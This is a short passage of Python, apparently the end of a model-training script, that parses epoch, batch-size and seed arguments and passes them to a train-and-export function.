    ap.add_argument("--epochs", type=int, default=18)
    ap.add_argument("--batch-size", type=int, default=512)
    ap.add_argument("--seed", type=int, default=2027)
    args = ap.parse_args()
    train_and_export(Path(args.out_dir), n_total=args.n_total, epochs=args.epochs, batch_size=args.batch_size, seed=args.seed)
